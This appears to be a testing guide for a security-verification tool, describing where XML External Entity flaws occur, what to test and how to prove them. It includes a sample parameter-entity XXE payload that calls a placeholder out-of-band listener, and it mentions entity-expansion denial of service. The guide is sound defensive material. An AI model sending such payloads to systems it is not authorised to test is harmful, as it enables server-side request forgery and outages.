# XML External Entities

An XML parser loads files or URLs, or expands entities, named inside the input.

## Where to look

- SAML responses and metadata, SOAP, RSS and sitemap importers, and payment or shipping webhooks.
- Files that are XML inside: SVG, DOCX, XLSX, EPUB, and PDF XMP metadata. Image pipelines may parse SVG on upload.
- **Node:** `libxmljs` with `noent`, `dtdload` or `replaceEntities`. Pure JavaScript parsers such as `xml2js` and `fast-xml-parser` do not
  fetch external entities, but still check how they expand internal ones.
- **Elsewhere:** Java `DocumentBuilderFactory`, `SAXParser`, `XMLInputFactory` and `TransformerFactory`; Python `lxml` with `resolve_entities`;
  PHP with `LIBXML_NOENT`; .NET with an `XmlResolver`.

Search: `libxml|noent|DOMParser|DocumentBuilder|SAXParser|XMLInputFactory|lxml|etree|xml2js|LIBXML_NOENT|svg`

## What to test

1. An external general entity, then an external parameter entity. Some parsers block only the first.
2. An external DTD and `XInclude`, which may stay enabled when entities are off.
3. The same document in UTF-16, and in each accepted content type. A JSON route may also accept XML.
4. The XML inside an uploaded archive, not only the direct endpoint.
5. Nested internal entities, for expansion cost.

## Prove it

An outgoing request proves that the parser resolves external entities:

```json
{"actorSteps": [{"method": "POST", "path": "/import", "headers": {"Content-Type": "application/xml"},
                 "body": "<!DOCTYPE r [<!ENTITY % x SYSTEM \"{oobUrl}\"> %x;]><r/>"}]}
```

- `web-ssrf-oob` on a `web-contract` target. The Verifier listens on `127.0.0.1`, so the app must run on the same machine
  and not in a container without host networking. A refuted run on a remote app proves nothing.
- Entity expansion that takes the server down: `web-dos` on an `http-server` target, with at most 10 requests.

**No oracle yet:** reading a local file into the response. Prove the external entity with `{oobUrl}` and describe the file read as an
assumption until it is shown.

## Clean means

Every parser and its flags were listed, including those inside archive and image libraries, and DTDs are rejected or
external access is disabled. The parameter-entity witness was refuted against an app that can reach the listener.

## Not a finding

An XML parse error, a DTD that is accepted but never resolved, or slow parsing that recovers within seconds.
